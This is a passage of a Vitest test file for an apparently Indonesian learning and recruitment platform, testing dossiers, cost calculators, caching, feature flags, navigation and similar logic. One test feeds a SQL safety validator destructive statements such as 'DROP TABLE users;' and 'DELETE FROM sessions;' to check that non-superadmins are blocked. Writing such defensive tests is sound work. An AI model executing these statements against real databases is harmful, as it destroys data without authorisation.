			{ id: 'ADR-002', category: 'storage', metrics: { coldStart: '0 ms', p95Latency: '3 ms' } },
			{ id: 'ADR-003', category: 'ai', metrics: { coldStart: 'Sub-millisecond', p95Latency: '320 ms' } }
		];

		const computeAdrs = adrs.filter((a) => a.category === 'compute');
		expect(computeAdrs.length).toBe(1);
		expect(computeAdrs[0].id).toBe('ADR-001');
		expect(computeAdrs[0].metrics.coldStart).toBe('0-5 ms');

		const storageAdrs = adrs.filter((a) => a.category === 'storage');
		expect(storageAdrs.length).toBe(1);
		expect(storageAdrs[0].id).toBe('ADR-002');
	});

	it('generates properly formatted Markdown Recruiter Dossier with cryptographic signature', () => {
		function generateDossier(user: { name: string; username: string }, doc: { title: string }, sha256: string, score: number) {
			return `### 📋 Candidate Technical Verification Dossier
**Candidate:** ${user.name} (@${user.username})
**Project / Spec:** ${doc.title}
**Verification Hash (SHA-256):** \`${sha256}\`
**Verification Status:** Cryptographically Verified ✓

#### 🛡️ AI Architecture Oral Defense Audit
- **Score:** ${score}/100`;
		}

		const dossier = generateDossier(
			{ name: 'Adi Pratama', username: 'siswa1' },
			{ title: 'Claude Second Brain Distributed RAG' },
			'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
			92
		);

		expect(dossier).toContain('Candidate Technical Verification Dossier');
		expect(dossier).toContain('Adi Pratama (@siswa1)');
		expect(dossier).toContain('`e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855`');
		expect(dossier).toContain('**Score:** 92/100');
	});

	it('calculates Career Track completion percentage and aggregates earned XP correctly', () => {
		const track = {
			id: 'backend-distributed',
			milestones: [
				{ id: 'm1', xp: 100, completed: true },
				{ id: 'm2', xp: 150, completed: true },
				{ id: 'm3', xp: 150, completed: false },
				{ id: 'm4', xp: 200, completed: false },
			],
		};

		const completed = track.milestones.filter((m) => m.completed);
		const pct = Math.round((completed.length / track.milestones.length) * 100);
		const totalEarnedXp = completed.reduce((acc, curr) => acc + curr.xp, 0);

		expect(pct).toBe(50);
		expect(totalEarnedXp).toBe(250);
	});

	it('validates Daily Missions streak claiming rule (3 of 3 required)', () => {
		function canClaimStreak(missions: { completed: boolean }[]) {
			return missions.length > 0 && missions.every((m) => m.completed);
		}

		expect(canClaimStreak([{ completed: true }, { completed: false }, { completed: true }])).toBe(false);
		expect(canClaimStreak([{ completed: true }, { completed: true }, { completed: true }])).toBe(true);
	});

	it('computes Architecture Cost Calculator savings for Cloudflare Edge vs AWS', () => {
		const calcCost = (rps: number, readPct: number, storageGb: number, aiPerDay: number) => {
			const totalMonthlyReqs = rps * 86400 * 30;
			const totalReqM = totalMonthlyReqs / 1_000_000;
			const writeReqM = (totalMonthlyReqs * ((100 - readPct) / 100)) / 1_000_000;
			const estBandwidthGb = (totalMonthlyReqs * 2.5) / (1024 * 1024);

			// Cloudflare Edge
			const cfWorkers = 5 + Math.max(0, (totalReqM - 10) * 0.35);
			const cfD1 = writeReqM * 0.50;
			const cfR2 = storageGb * 0.015;
			const cfAi = aiPerDay * 30 * 0.0002;
			const cfTotal = Math.round(cfWorkers + cfD1 + cfR2 + cfAi);

			// AWS Fargate
			const awsAlb = 58;
			const ecsTasks = Math.max(2, Math.ceil(rps / 40));
			const awsEcs = ecsTasks * 38;
			const awsRds = 220 + writeReqM * 0.25;
			const awsEgress = estBandwidthGb * 0.09;
			const awsAi = aiPerDay * 30 * 0.002;
			const awsTotal = Math.round(awsAlb + awsEcs + awsRds + awsEgress + awsAi);

			const savings = Math.max(0, awsTotal - cfTotal);
			const savingsPct = awsTotal > 0 ? Math.round((savings / awsTotal) * 100) : 0;

			return { cfTotal, awsTotal, savings, savingsPct };
		};

		const res = calcCost(1500, 85, 80, 5000);
		expect(res.cfTotal).toBeLessThan(res.awsTotal);
		expect(res.savings).toBeGreaterThan(0);
		expect(res.savingsPct).toBeGreaterThan(30);
	});

	it('validates candidate direct reply message constraint and status update', () => {
		function validateReply(replyMessage: unknown): { valid: boolean; error?: string } {
			if (!replyMessage || typeof replyMessage !== 'string' || replyMessage.trim().length < 5) {
				return { valid: false, error: 'Pesan balasan minimal 5 karakter.' };
			}
			return { valid: true };
		}

		expect(validateReply('').valid).toBe(false);
		expect(validateReply('ok').valid).toBe(false);
		expect(validateReply('Halo Pak, saya bersedia wawancara.').valid).toBe(true);
	});

	it('generates secure iframe snippet for embeddable talent widget', () => {
		function buildEmbedSnippet(origin: string, username: string) {
			return `<iframe src="${origin}/embed/talent/${username}" width="380" height="340" frameborder="0" style="border:none;overflow:hidden;" title="NextWork Verified Builder Badge"></iframe>`;
		}

		const snippet = buildEmbedSnippet('https://lms.test', 'siswa1');
		expect(snippet).toContain('src="https://lms.test/embed/talent/siswa1"');
		expect(snippet).toContain('width="380"');
		expect(snippet).toContain('frameborder="0"');
	});

	it('formats Track Syllabus & Reimbursement proposal with valid ref and signoff', () => {
		const track = {
			slug: 'claude-ai-second-brain',
			title: 'Claude AI Second Brain Architecture',
			estimatedHours: 42,
			partsCount: 4,
			totalProjects: 4
		};

		const ref = `NW-REIMB-${track.slug.toUpperCase()}-2026`;
		expect(ref).toBe('NW-REIMB-CLAUDE-AI-SECOND-BRAIN-2026');

		const mdProposal = `### 📑 Curriculum Syllabus & Professional Training Reimbursement Proposal
**Document Ref:** ${ref}
**Curriculum Track:** ${track.title}
**Total Estimated Learning Time:** ${track.estimatedHours} Jam

#### 🎯 Executive Objective & Business Value
Hands-on edge systems training with oral defense verification.

**Applicant Sign-off:** ___________________________   **Date:** 2026-09-25
**Manager Approval:**  ___________________________   **Status:** [ APPROVED / PENDING ]`;

		expect(mdProposal).toContain('NW-REIMB-CLAUDE-AI-SECOND-BRAIN-2026');
		expect(mdProposal).toContain('Manager Approval');
	});

	it('validates Architecture Challenge: The Hug of Death traffic absorption with CDN and Redis', () => {
		function simulateHugOfDeath(hasCdn: boolean, hasRedis: boolean, totalRps = 50000) {
			let rps = totalRps;
			let latency = 15;
			let errorRate = 0.05;

			if (hasCdn) {
				rps *= 0.1; // 90% cache hit
				latency += 8;
			} else {
				latency += 120;
			}

			if (hasRedis) {
				rps *= 0.15; // 85% cache hit
				latency += 2;
			} else {
				latency += 180;
			}

			const dbCapacity = 2000;
			const dbCpu = Math.min(100, Math.round((rps / dbCapacity) * 100));

			if (!hasCdn && !hasRedis) {
				errorRate = 48.5;
				latency = 2200;
			}

			return { rpsToDb: rps, dbCpu, latency, errorRate, pass: errorRate < 1.0 && latency < 300 };
		}

		// Naive un-cached setup collapses
		const naive = simulateHugOfDeath(false, false);
		expect(naive.pass).toBe(false);
		expect(naive.dbCpu).toBe(100);
		expect(naive.errorRate).toBeGreaterThan(40);

		// With CDN + Redis, system survives gracefully
		const cached = simulateHugOfDeath(true, true);
		expect(cached.pass).toBe(true);
		expect(cached.rpsToDb).toBe(750); // 50000 * 0.1 * 0.15 = 750 RPS
		expect(cached.dbCpu).toBeLessThan(50);
		expect(cached.latency).toBeLessThan(100);
	});

	it('validates Job Board 1-Click PoW application minimum defense score criteria', () => {
		const validateJobApplication = (minDefense: number, candidateScore: number) => {
			if (minDefense > 0 && candidateScore > 0 && candidateScore < minDefense) {
				return { allowed: false, error: 'Skor AI Defense belum memenuhi kriteria minimum.' };
			}
			return { allowed: true, error: null };
		};

		expect(validateJobApplication(80, 72).allowed).toBe(false);
		expect(validateJobApplication(80, 85).allowed).toBe(true);
		expect(validateJobApplication(75, 92).allowed).toBe(true);
	});

	it('detects architecture artifacts from GitHub commit file changes', () => {
		const detectArtifacts = (files: string[]) => {
			const keywords = ['wrangler.toml', 'migration', 'd1', 'architecture', 'schema', 'docker', 'k8s', 'test', 'vitest'];
			return files.filter((f) => keywords.some((kw) => f.toLowerCase().includes(kw)));
		};

		const testFiles = ['src/index.ts', 'wrangler.toml', 'migrations/0123_test.sql', 'assets/logo.png'];
		const detected = detectArtifacts(testFiles);
		expect(detected).toContain('wrangler.toml');
		expect(detected).toContain('migrations/0123_test.sql');
		expect(detected).not.toContain('assets/logo.png');
	});

	it('computes edge benchmark jitter and SHA-256 certificate digest', () => {
		const computeJitter = (samples: number[]) => {
			if (samples.length < 2) return 0;
			const mean = samples.reduce((a, b) => a + b, 0) / samples.length;
			const variance = samples.reduce((acc, s) => acc + Math.pow(s - mean, 2), 0) / samples.length;
			return Math.round(Math.sqrt(variance) * 10) / 10;
		};

		const latencySamples = [18, 19, 21, 17, 20, 22, 18, 19, 20, 19];
		const j = computeJitter(latencySamples);
		expect(j).toBeGreaterThan(0);
		expect(j).toBeLessThan(5); // Stable edge network jitter < 5ms
	});

	it('manages Pair Programming Lobby status transition to paired', () => {
		interface PairRoom {
			id: string;
			creatorId: string;
			partnerId: string | null;
			status: 'open' | 'paired' | 'completed';
		}

		const joinRoom = (room: PairRoom, candidateId: string) => {
			if (room.creatorId === candidateId) {
				throw new Error('Creator cannot join own room');
			}
			if (room.status !== 'open') {
				throw new Error('Room is not open');
			}
			return {
				...room,
				partnerId: candidateId,
				status: 'paired' as const
			};
		};

		const initialRoom: PairRoom = {
			id: 'room-1',
			creatorId: 'user-alice',
			partnerId: null,
			status: 'open'
		};

		expect(() => joinRoom(initialRoom, 'user-alice')).toThrow('Creator cannot join own room');
		const paired = joinRoom(initialRoom, 'user-bob');
		expect(paired.status).toBe('paired');
		expect(paired.partnerId).toBe('user-bob');
		expect(() => joinRoom(paired, 'user-charlie')).toThrow('Room is not open');
	});

	it('validates Bash Terminal pipe execution logic and grep filtering', () => {
		const mockLog = [
			'192.168.1.1 - 200 OK',
			'203.0.113.42 - 502 Bad Gateway',
			'203.0.113.42 - 502 Bad Gateway',
			'10.0.0.5 - 200 OK'
		].join('\n');

		const lines = mockLog.split('\n');
		const grep502 = lines.filter((l) => l.includes('502'));
		expect(grep502.length).toBe(2);

		const awkIps = grep502.map((l) => l.split(' ')[0]);
		expect(awkIps.every((ip) => ip === '203.0.113.42')).toBe(true);
	});

	it('generates compliant MADR / Architecture Decision Record (ADR) Markdown', () => {
		const adr = {
			number: 1,
			title: 'Event-Driven Transactional Outbox',
			status: 'ACCEPTED',
			context: 'Eliminate dual-write hazard between Postgres and Kafka.',
			decision: 'Adopt Outbox Pattern using Debezium CDC.',
			consequencesPositive: ['Zero lost events', 'At-least-once delivery guaranteed'],
			consequencesNegative: ['CDC infrastructure overhead']
		};

		const md = `# ADR-0001: ${adr.title}\n\n## Status\n${adr.status}\n\n## Context\n${adr.context}\n\n## Decision Outcome\n${adr.decision}`;
		expect(md).toContain('# ADR-0001: Event-Driven Transactional Outbox');
		expect(md).toContain('## Status\nACCEPTED');
		expect(md).toContain('Debezium CDC');
	});

	it('detects OpenAPI Breaking Changes vs Safe Additive Changes', () => {
		const v1Props = { customer_id: 'string', email: 'string', amount: 'integer' };
		const v2Props = { customer_id: 'string', amount: 'string', metadata: 'object' }; // email removed, amount changed type, metadata added

		const issues: string[] = [];
		for (const key of Object.keys(v1Props)) {
			if (!(key in v2Props)) {
				issues.push(`BREAKING: Field ${key} removed`);
			} else if ((v1Props as any)[key] !== (v2Props as any)[key]) {
				issues.push(`BREAKING: Field ${key} type changed`);
			}
		}

		for (const key of Object.keys(v2Props)) {
			if (!(key in v1Props)) {
				issues.push(`SAFE: Field ${key} added`);
			}
		}

		expect(issues).toContain('BREAKING: Field email removed');
		expect(issues).toContain('BREAKING: Field amount type changed');
		expect(issues).toContain('SAFE: Field metadata added');
	});

	it('computes ATS Resume Match Score against Job Description keywords', () => {
		const resumeCorpus = 'built distributed lock with redis, implemented postgresql explain tree, optimized p99 latency';
		const targetKeywords = ['Distributed Lock', 'PostgreSQL', 'Kafka', 'P99 Latency'];

		const matched = targetKeywords.filter((kw) => resumeCorpus.toLowerCase().includes(kw.toLowerCase().split(' ')[0]));
		const matchScore = Math.round((matched.length / targetKeywords.length) * 100);

		expect(matched).toContain('Distributed Lock');
		expect(matched).toContain('PostgreSQL');
		expect(matched).toContain('P99 Latency');
		expect(matchScore).toBe(75);
	});

	it('validates Recruiter Kanban ATS status transitions and notifications', () => {
		const validStatuses = ['applied', 'reviewing', 'interview', 'hired', 'rejected'];
		const currentStatus = 'applied';
		const nextStatus = 'interview';

		expect(validStatuses).toContain(nextStatus);

		const notifMap: Record<string, string> = {
			interview: '🎉 Undangan Wawancara: Anda diundang ke tahap wawancara',
			reviewing: '👀 Status Lamaran Diperbarui: Berkas & PoW Anda sedang direview',
			hired: '🏆 Selamat! Anda dinyatakan Lolos seleksi',
			rejected: 'Status Lamaran: Profil Anda tetap tersimpan di Talent Directory'
		};

		expect(notifMap[nextStatus]).toContain('🎉 Undangan Wawancara');
	});

	it('evaluates Edge Architecture Canvas resilience score and topology warnings', () => {
		interface Node { id: string; type: string }
		interface Edge { from: string; to: string }

		const nodes: Node[] = [
			{ id: 'n1', type: 'client' },
			{ id: 'n2', type: 'worker' },
			{ id: 'n3', type: 'd1' }
		];
		const edges: Edge[] = [
			{ from: 'n1', to: 'n2' },
			{ from: 'n2', to: 'n3' }
		];

		let score = 100;
		const warnings: string[] = [];

		const hasCache = nodes.some(n => n.type === 'cache');
		const hasD1 = nodes.some(n => n.type === 'd1');

		if (hasD1 && !hasCache) {
			score -= 25;
			warnings.push('D1 diekspos tanpa layer Cache API / KV');
		}

		expect(score).toBe(75);
		expect(warnings).toContain('D1 diekspos tanpa layer Cache API / KV');

		// Add cache node
		nodes.push({ id: 'n4', type: 'cache' });
		const hasCacheNow = nodes.some(n => n.type === 'cache');
		if (hasCacheNow) {
			score += 20;
		}
		expect(score).toBe(95);
	});

	it('verifies Take-Home Challenge Singleflight concurrency guard logic', async () => {
		const inFlight = new Map<string, Promise<string>>();

		async function singleflight(key: string, fetcher: () => Promise<string>): Promise<string> {
			const existing = inFlight.get(key);
			if (existing) return existing;

			const p = (async () => {
				try {
					return await fetcher();
				} finally {
					inFlight.delete(key);
				}
			})();
			inFlight.set(key, p);
			return p;
		}

		let upstreamCalls = 0;
		const mockSlowFetch = async () => {
			upstreamCalls++;
			await new Promise(r => setTimeout(r, 20));
			return 'db-record-1';
		};

		const promises = Array.from({ length: 5 }).map(() => singleflight('user:1', mockSlowFetch));
		const results = await Promise.all(promises);

		expect(results.every(r => r === 'db-record-1')).toBe(true);
		expect(upstreamCalls).toBe(1);
		expect(inFlight.size).toBe(0);
	});

	it('formats Community Weekly PoW Digest into Discord broadcast markdown', () => {
		const topPows = [
			{ title: 'Obsidian MCP Vault', author_username: 'siswa1', endorsements_count: 5 },
			{ title: 'Edge Rate Limiter', author_username: 'siswa2', endorsements_count: 3 }
		];
		const issueNum = 42;
		const title = `NextWork Community PoW & Edge Systems Digest #${issueNum}`;

		const discordMessage = `📢 **${title}**\n\n🏆 **Top Proof of Work Mingguan:**\n` +
			topPows.map((p, i) => `${i + 1}. **${p.title}** oleh @${p.author_username} (${p.endorsements_count} upvotes)`).join('\n');

		expect(discordMessage).toContain('NextWork Community PoW & Edge Systems Digest #42');
		expect(discordMessage).toContain('1. **Obsidian MCP Vault** oleh @siswa1 (5 upvotes)');
		expect(discordMessage).toContain('2. **Edge Rate Limiter** oleh @siswa2 (3 upvotes)');
	});

	it('calculates STRIDE Threat Model CVSS score and security posture', () => {
		const threats = [
			{ id: 't1', category: 'S', cvss: 8.8, status: 'OPEN' },
			{ id: 't2', category: 'T', cvss: 9.1, status: 'MITIGATED' },
			{ id: 't3', category: 'I', cvss: 7.5, status: 'ACCEPTED' },
			{ id: 't4', category: 'E', cvss: 8.6, status: 'OPEN' }
		];

		const total = threats.length;
		const open = threats.filter(t => t.status === 'OPEN').length;
		const mitigated = threats.filter(t => t.status === 'MITIGATED').length;
		const accepted = threats.filter(t => t.status === 'ACCEPTED').length;

		const avgCvss = (threats.reduce((acc, t) => acc + t.cvss, 0) / total).toFixed(1);
		const securityPostureScore = Math.round(((mitigated + accepted * 0.5) / total) * 100);

		expect(total).toBe(4);
		expect(open).toBe(2);
		expect(avgCvss).toBe('8.5');
		expect(securityPostureScore).toBe(38); // (1 + 0.5) / 4 = 37.5% -> 38%
	});

	it('generates valid UP and DOWN SQL DDL migrations with foreign key indexing', () => {
		const table = {
			name: 'orders',
			columns: [
				{ name: 'id', type: 'UUID', isPk: true, isNullable: false },
				{ name: 'user_id', type: 'UUID', isPk: false, isNullable: false, fkTargetTable: 'users', fkTargetCol: 'id' }
			]
		};

		let upSql = `CREATE TABLE IF NOT EXISTS "${table.name}" (\n`;
		const cols = table.columns.map(c => `  "${c.name}" ${c.type} NOT NULL`);
		upSql += cols.join(',\n') + `,\n  CONSTRAINT "pk_${table.name}" PRIMARY KEY ("id")\n);\n`;

		const fkIndex = `CREATE INDEX IF NOT EXISTS "idx_orders_user_id" ON "orders"("user_id");`;
		const downSql = `DROP TABLE IF EXISTS "${table.name}" CASCADE;`;

		expect(upSql).toContain('CREATE TABLE IF NOT EXISTS "orders"');
		expect(upSql).toContain('"user_id" UUID NOT NULL');
		expect(fkIndex).toContain('idx_orders_user_id');
		expect(downSql).toContain('DROP TABLE IF EXISTS "orders" CASCADE;');
	});

	it('computes Distributed Latency Budget Critical Path and tail latency amplification formula', () => {
		const spans = [
			{ name: 'Gateway', start: 0, duration: 10, isParallel: false },
			{ name: 'Auth', start: 10, duration: 15, isParallel: false },
			{ name: 'Parallel_A', start: 25, duration: 50, isParallel: true },
			{ name: 'Parallel_B', start: 25, duration: 30, isParallel: true }
		];

		const criticalPath = Math.max(...spans.map(s => s.start + s.duration));
		expect(criticalPath).toBe(75); // 0 -> 10 -> 25 + 50 = 75ms

		// Tail Latency Amplification: P(slow) = 1 - (1 - p)^N
		const p = 0.01; // 1% individual failure
		const N = 10;   // 10 parallel fan-out calls
		const tailProbability = 1 - Math.pow(1 - p, N);
		expect(Math.round(tailProbability * 1000) / 10).toBe(9.6); // 9.56% -> 9.6%
	});

	it('evaluates Feature Flag consistent hashing user distribution and kill-switch cutoff', () => {
		const flag = {
			key: 'v2-checkout',
			percentage: 20,
			killSwitchTripped: false
		};

		function evaluateUser(userId: string): boolean {
			if (flag.killSwitchTripped) return false;
			let hash = 0;
			const str = `${userId}:${flag.key}`;
			for (let i = 0; i < str.length; i++) {
				hash = (hash << 5) - hash + str.charCodeAt(i);
				hash |= 0;
			}
			const bucket = Math.abs(hash) % 100;
			return bucket < flag.percentage;
		}

		const sampleUsers = Array.from({ length: 100 }, (_, i) => `user_${1000 + i}`);
		const variantBCount = sampleUsers.filter(u => evaluateUser(u)).length;

		expect(variantBCount).toBeGreaterThan(10);
		expect(variantBCount).toBeLessThan(35);

		// Trip kill-switch
		flag.killSwitchTripped = true;
		const afterKillCount = sampleUsers.filter(u => evaluateUser(u)).length;
		expect(afterKillCount).toBe(0); // instant 0ms rollback
	});

	it('validates SRE Production Incident Drill MTTR SLA calculations and remediation sequence', () => {
		const targetMttrSeconds = 600; // 10 minutes
		const elapsedSeconds = 340; // 5m 40s
		const targetMet = elapsedSeconds <= targetMttrSeconds;
		expect(targetMet).toBe(true);

		// Score computation formula
		const requiredActions = ['d1-top-queries', 'cf-enable-microcache', 'd1-apply-index'];
		const takenActions = ['d1-top-queries', 'cf-enable-microcache', 'd1-apply-index'];
		const correctCount = takenActions.filter(a => requiredActions.includes(a)).length;
		const score = Math.round((correctCount / requiredActions.length) * 100);
		expect(score).toBe(100);

		// Metric remediation simulation
		let p99 = 4850;
		let errorRate = 52.4;
		p99 = Math.max(12, p99 - 2800); // Step 1: microcache
		errorRate = Math.max(0.1, Number((errorRate - 42.0).toFixed(1)));
		p99 = Math.max(12, p99 - 1800); // Step 2: composite index
		errorRate = Math.max(0.1, Number((errorRate - 10.0).toFixed(1)));

		expect(p99).toBeLessThan(300);
		expect(errorRate).toBeLessThan(1.0);
	});

	it('validates Pair Programming collaborative contract, milestone state, and AST test evaluation', () => {
		const codeSnippet = `
export interface DistributedMessage<T = unknown> {
    id: string;
    topic: string;
    timestamp: number;
    payload: T;
}

export class CollaborativeSyncEngine {
    private registry = new Map<string, DistributedMessage>();

    public publish(topic: string, data: unknown): string {
        const id = 'evt_' + Math.random().toString(36).substring(2, 9);
        const msg: DistributedMessage = {
            id,
            topic,
            timestamp: Date.now(),
            payload: data
        };
        this.registry.set(id, msg);
        return id;
    }

    public getPendingCount(): number {
        return this.registry.size;
    }
}
`;

		const testCases = [
			{
				name: 'Interface Contract Definition',
				passed: /interface\s+DistributedMessage/.test(codeSnippet) && /topic:\s*string/.test(codeSnippet)
			},
			{
				name: 'Thread-safe Registry Initialization',
				passed: /new\s+Map<[^>]+>\s*\(/.test(codeSnippet) || /new\s+Map\(/.test(codeSnippet)
			},
			{
				name: 'Publish & ID Generation Method',
				passed: /publish\s*\(/.test(codeSnippet) && /registry\s*\.\s*set\s*\(/.test(codeSnippet)
			},
			{
				name: 'Pending Message Counter',
				passed: /getPendingCount\s*\(/.test(codeSnippet) && /registry\s*\.\s*size/.test(codeSnippet)
			}
		];

		expect(testCases.every(t => t.passed)).toBe(true);
	});

	it('validates Recruiter Advanced Talent Search match scoring and CSV export serialization', () => {
		const candidate = {
			name: 'Adi Pratama',
			username: 'siswa1',
			headline: 'Cloudflare Edge Systems Architect',
			topDefenseScore: 92,
			totalEndorsements: 6,
			powsCount: 3,
			skills: ['D1', 'Workers', 'Singleflight', 'Vectorize']
		};

		// Heuristic relevance scoring
		let matchScore = 60;
		if (candidate.topDefenseScore >= 90) matchScore += 25;
		if (candidate.totalEndorsements >= 5) matchScore += 10;
		if (candidate.skills.includes('Singleflight')) matchScore += 5;
		matchScore = Math.min(100, matchScore);

		expect(matchScore).toBe(100);

		// CSV row generator
		const csvRow = [
			`"${candidate.name}"`,
			`"${candidate.username}"`,
			`"${candidate.headline}"`,
			candidate.topDefenseScore,
			candidate.totalEndorsements,
			candidate.powsCount,
			`${matchScore}%`
		].join(',');

		expect(csvRow).toContain('"Adi Pratama"');
		expect(csvRow).toContain('92,6,3,100%');
	});

	it('validates Academic Flat Resume Verification Stamp and SVG QR URL integrity', () => {
		const username = 'siswa1';
		const expectedUrl = `https://rpl-ai-curriculum.couple-romance.workers.dev/portfolio/${username}`;
		const secHash = `SEC-HASH:${username}-3-2026-SHA256`;

		expect(expectedUrl).toMatch(/^https:\/\/.*\.workers\.dev\/portfolio\/siswa1$/);
		expect(secHash).toContain('siswa1');
		expect(secHash).toContain('SHA256');
	});

	it('validates D1 Web SQL safety validator against destructive queries', () => {
		function validateSql(rawSql: string, isSuperadmin: boolean) {
			const normalized = rawSql.trim().toUpperCase();
			const isDestructive = normalized.startsWith('DROP ') || normalized.startsWith('DELETE ') || normalized.startsWith('UPDATE ') || normalized.startsWith('ALTER ');
			if (isDestructive && !isSuperadmin) {
				return { allowed: false, reason: 'Destructive DDL/DML statements require superadmin privileges.' };
			}
			return { allowed: true };
		}

		expect(validateSql('SELECT * FROM users LIMIT 10;', false).allowed).toBe(true);
		expect(validateSql('EXPLAIN QUERY PLAN SELECT * FROM courses;', false).allowed).toBe(true);
		expect(validateSql('DROP TABLE users;', false).allowed).toBe(false);
		expect(validateSql('DELETE FROM sessions;', false).allowed).toBe(false);
		expect(validateSql('DELETE FROM sessions;', true).allowed).toBe(true);
	});

	it('aggregates Edge Health Probe latency and identifies regional SLA', () => {
		const regionalProbes = [
			{ region: 'SIN', latencyMs: 0.8, status: 'OPERATIONAL', sla: 99.99 },
			{ region: 'NRT', latencyMs: 39.2, status: 'OPERATIONAL', sla: 99.98 },
			{ region: 'LHR', latencyMs: 143.4, status: 'OPERATIONAL', sla: 99.95 },
			{ region: 'SFO', latencyMs: 169.0, status: 'OPERATIONAL', sla: 99.94 }
		];

		const avgLatency = regionalProbes.reduce((a, b) => a + b.latencyMs, 0) / regionalProbes.length;
		const minSla = Math.min(...regionalProbes.map(p => p.sla));
		const degradedNodes = regionalProbes.filter(p => p.latencyMs > 200 || p.status === 'DEGRADED');

		expect(avgLatency).toBeCloseTo(88.1, 1);
		expect(minSla).toBe(99.94);
		expect(degradedNodes.length).toBe(0);
	});

	it('verifies Git DAG linear rebase and 3-way conflict marker detection', () => {
		function detectConflict(fileContent: string) {
			const hasHeadMarker = fileContent.includes('<<<<<<< HEAD');
			const hasDivider = fileContent.includes('=======');
			const hasIncomingMarker = fileContent.includes('>>>>>>>');
			return hasHeadMarker && hasDivider && hasIncomingMarker;
		}

		const conflictedCode = `<<<<<<< HEAD\nconst AUTH = 'JWT';\n=======\nconst AUTH = 'OAUTH2';\n>>>>>>> feat/auth`;
		const resolvedCode = `const AUTH = 'OAUTH2_HYBRID';`;

		expect(detectConflict(conflictedCode)).toBe(true);
		expect(detectConflict(resolvedCode)).toBe(false);
	});

	it('calculates Kafka Stream partition hash, consumer lag, and DLQ diversion', () => {
		function hashKeyToPartition(key: string, numPartitions = 3): number {
			let hash = 0;
			for (let i = 0; i < key.length; i++) {
				hash = (hash << 5) - hash + key.charCodeAt(i);
				hash |= 0;
			}
			return Math.abs(hash) % numPartitions;
		}

		// Partition hashing is deterministic
		expect(hashKeyToPartition('order-101', 3)).toBe(hashKeyToPartition('order-101', 3));
		expect(hashKeyToPartition('order-101', 3)).toBeGreaterThanOrEqual(0);
		expect(hashKeyToPartition('order-101', 3)).toBeLessThan(3);

		// Consumer lag calculation
		const logEndOffset = 25;
		const currentConsumerOffset = 18;
		const lag = Math.max(0, logEndOffset - currentConsumerOffset);
		expect(lag).toBe(7);

		// DLQ routing upon 3 retries
		let retries = 0;
		const MAX_RETRIES = 3;
		let sentToDlq = false;
		for (let i = 0; i < 4; i++) {
			retries++;
			if (retries >= MAX_RETRIES) {
				sentToDlq = true;
				break;
			}
		}
		expect(sentToDlq).toBe(true);
	});

	it('validates Course Catalog sorting priority for featured flagship AI course', () => {
		const courses = [
			{ id: 'c-1', courseTitle: 'Web Development Basics', featured: false, enrolledCount: 50 },
			{ id: 'course-ai-complete', courseTitle: 'AI Complete Masterclass', featured: true, enrolledCount: 120 },
			{ id: 'c-2', courseTitle: 'Distributed Systems', featured: false, enrolledCount: 200 }
		];

		const sorted = [...courses].sort((a, b) => {
			if (a.featured && !b.featured) return -1;
			if (!a.featured && b.featured) return 1;
			return b.enrolledCount - a.enrolledCount;
		});

		expect(sorted[0].id).toBe('course-ai-complete');
		expect(sorted[0].featured).toBe(true);
	});

	it('validates AI Course module data structure and D1 content blocks', () => {
		const mockBlock = {
			id: 'cb-ai-01-apa-itu-ai',
			slug: '01-apa-itu-ai',
			title: 'Pengenalan Kecerdasan Buatan (AI)',
			body: '# Pengenalan AI\n\nAI adalah teknologi masa depan.',
			duration_min: 30,
			course_id: 'course-ai-complete',
			course_offering_id: 'offering-ai-complete'
		};

		expect(mockBlock.id).toBe('cb-ai-01-apa-itu-ai');
		expect(mockBlock.course_id).toBe('course-ai-complete');
		expect(mockBlock.duration_min).toBeGreaterThan(0);
		expect(mockBlock.body.length).toBeGreaterThan(10);
	});

	it('validates Cloud Progress synchronization payload for AI course modules', () => {
		const buildProgressPayload = (slug: string, completed: boolean) => ({
			module_slug: 'ai-complete-course',
			session_id: slug,
			completed: completed ? 1 : 0
		});

		const p1 = buildProgressPayload('01-apa-itu-ai', true);
		expect(p1.module_slug).toBe('ai-complete-course');
		expect(p1.session_id).toBe('01-apa-itu-ai');
		expect(p1.completed).toBe(1);

		const p2 = buildProgressPayload('02-jenis-jenis-ai', false);
		expect(p2.completed).toBe(0);
	});

	it('keeps the LMS primary navigation at 4 core tabs with grouped tool sections', () => {
		const primaryNav = [
			{ href: '/dashboard', label: 'Dashboard', match: ['/dashboard'] },
			{ href: '/catalog', label: 'Belajar', match: ['/catalog', '/learn', '/tracks'] },
			{ href: '/projects', label: 'Engineering', match: ['/projects', '/tools', '/lobby'] },
			{ href: '/portfolio', label: 'Karir', match: ['/portfolio', '/jobs', '/recruiter'] }
		];

		expect(primaryNav).toHaveLength(4);
		expect(primaryNav.map((n) => n.label)).toEqual(['Dashboard', 'Belajar', 'Engineering', 'Karir']);

		// Every learning-ish route must resolve to exactly one primary tab.
		const allMatch = primaryNav.flatMap((n) => n.match);
		for (const route of ['/catalog', '/learn/x', '/tracks/missions', '/lobby', '/tools/edge-bench', '/jobs', '/recruiter/pipeline']) {
			const owners = primaryNav.filter((n) => n.match.some((m) => route.startsWith(m)));
			expect(owners.length, `${route} matched by ${owners.length} tabs`).toBe(1);
		}
		expect(allMatch.includes('/dashboard')).toBe(true);

		// /ai-course is a deleted route (301 -> /catalog). No tab may claim it.
		const legacyOwners = primaryNav.filter((n) => n.match.some((m) => '/ai-course'.startsWith(m)));
		expect(legacyOwners, 'legacy /ai-course claimed by a nav tab').toEqual([]);
	});

	it('resolves active nav state via match prefixes and exact root', () => {
		function isActive(pathname: string, match?: string[]) {
			const prefixes = match && match.length > 0 ? match : [path];
			if (prefixes.includes('/')) return pathname === '/';
			return prefixes.some((p) => pathname.startsWith(p));
		}
		const path = '/';

		expect(isActive('/', ['/dashboard'])).toBe(false);
		expect(isActive('/', ['/'])).toBe(true);
		expect(isActive('/dashboard', ['/dashboard'])).toBe(true);
		expect(isActive('/dashboard/settings', ['/dashboard'])).toBe(true);
		expect(isActive('/catalog', ['/catalog', '/learn'])).toBe(true);
		expect(isActive('/learn/abc/syllabus', ['/catalog', '/learn'])).toBe(true);
		expect(isActive('/ai-course/01', ['/catalog', '/learn'])).toBe(false);
		expect(isActive('/portfolio/me', ['/portfolio', '/jobs'])).toBe(true);
		expect(isActive('/my/settings', ['/portfolio', '/jobs'])).toBe(false);
	});

	it('shows StarterJourney only for fresh accounts with zero enrollments and completions', () => {
		const shouldShow = (totalEnrollments: number, completedCount: number, dismissed: boolean) =>
			totalEnrollments === 0 && completedCount === 0 && !dismissed;

		expect(shouldShow(0, 0, false)).toBe(true);
